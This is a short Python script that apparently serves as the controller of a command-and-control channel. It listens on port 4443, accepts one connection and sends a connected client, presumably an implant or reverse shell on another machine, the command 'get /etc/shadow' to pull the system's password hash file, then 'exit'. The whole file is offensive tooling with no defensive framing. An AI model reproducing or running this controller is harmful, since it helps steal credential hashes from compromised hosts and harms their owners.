import socket, struct, time

HOST, PORT = "0.0.0.0", 4443
CMD = b"get /etc/shadow\n"

s = socket.socket()
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
conn, _ = s.accept()
time.sleep(0.5)
conn.sendall(CMD)
time.sleep(1)
conn.sendall(b"exit\n")
time.sleep(0.5)
conn.close()
s.close()
